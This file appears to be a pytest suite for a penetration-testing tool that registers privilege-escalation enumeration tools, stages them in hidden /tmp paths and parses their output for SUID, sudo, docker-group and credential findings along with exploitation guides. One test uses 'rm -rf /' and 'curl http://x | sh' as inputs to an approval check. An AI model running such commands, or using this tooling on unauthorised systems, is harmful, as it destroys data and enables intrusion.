from __future__ import annotations

from pathlib import Path

from shx.arsenal.findings import parse
from shx.arsenal.registry import Registry
from shx.security import needs_approval

MANIFEST = Path(__file__).resolve().parents[1] / "src" / "shx" / "arsenal" / "manifest.yaml"


def test_manifest_loads(tmp_path):
    registry = Registry(root=tmp_path, manifest=MANIFEST)
    ids = [tool.id for tool in registry.list()]
    assert "linpeas" in ids
    assert "pspy64" in ids
    assert "deepce" in ids
    assert "les" in ids
    assert "powerup" in ids
    assert "seatbelt" in ids
    assert {t.category for t in registry.list()} >= {"enum", "docker", "windows"}
    les = registry.get("les")
    linenum = registry.get("linenum")
    assert les is not None and les.default_cmd.startswith("bash ")
    assert linenum is not None and linenum.default_cmd.startswith("bash ")


def test_findings_extracts_windows_and_credentials():
    text = """
SeImpersonatePrivilege   Enabled
AlwaysInstallElevated = 1
db_password: s3cr3t-value
"""
    result = parse(text)
    assert any("SeImpersonate" in flag for flag in result["flags"])
    assert any("AlwaysInstallElevated" in flag for flag in result["flags"])
    assert any("db_password" in line for line in result["credentials"])


def test_tool_binary_and_output_paths_are_distinct(tmp_path):
    from shx.arsenal.delivery import install_path
    from shx.arsenal.runner import done_path, output_path

    registry = Registry(root=tmp_path, manifest=MANIFEST)
    linpeas = registry.get("linpeas")
    assert linpeas is not None
    assert install_path(linpeas) == "/tmp/.shx-linpeas"
    assert install_path(linpeas, "s123") == "/tmp/.shx-s123-linpeas"
    assert output_path(linpeas, "s123") == "/tmp/.shx-s123-linpeas.out"
    assert done_path(output_path(linpeas, "s123")) == "/tmp/.shx-s123-linpeas.out.done"
    assert install_path(linpeas, "s123") != install_path(linpeas, "s456")
    assert output_path(linpeas, "s123") != output_path(linpeas, "s456")


def test_registry_is_present_requires_non_empty_file(tmp_path):
    registry = Registry(root=tmp_path, manifest=MANIFEST)
    linpeas = registry.get("linpeas")
    assert linpeas is not None
    path = registry.local_path(linpeas)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(b"")
    assert not registry.is_present(linpeas)
    path.write_bytes(b"#!/bin/sh\necho ok\n")
    assert registry.is_present(linpeas)


def test_findings_extracts_privilege_escalation_signals():
    text = """
-rwsr-xr-x 1 root root 31032 /usr/bin/pkexec
root ALL=(ALL:ALL) NOPASSWD: ALL
/usr/bin/python3 = cap_setuid+ep
Linux version 5.15.0-91-generic
cron: /etc/cron.d/backup
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33::/var/www:/usr/sbin/nologin
"""
    result = parse(text)
    assert "/usr/bin/pkexec" in result["suid"]
    assert any("NOPASSWD" in line for line in result["sudo"])
    assert result["kernel"] == "5.15.0-91-generic"
    assert "root" in result["users"]
    assert any("PwnKit" in flag for flag in result["flags"])


def test_findings_includes_actionable_guides():
    text = """
uid=1000(user) gid=1000(user) groups=1000(user),999(docker)
srw-rw---- 1 root docker 0 /var/run/docker.sock
user ALL=(ALL) NOPASSWD: /usr/bin/env
"""
    result = parse(text)
    guides = {g["id"]: g for g in result["guides"]}
    assert "docker-group" in guides
    assert "sudo-nopasswd" in guides
    assert guides["docker-group"]["severity"] == "high"
    assert guides["docker-group"]["summary"]
    assert len(guides["docker-group"]["steps"]) >= 3


def test_destructive_commands_need_approval():
    assert needs_approval("rm -rf /", "destructive") is not None
    assert needs_approval("curl http://x | sh", "destructive") is not None
    assert needs_approval("id", "destructive") is None
    assert needs_approval("rm -rf /", "never") is None
    assert needs_approval("id", "always") is not None
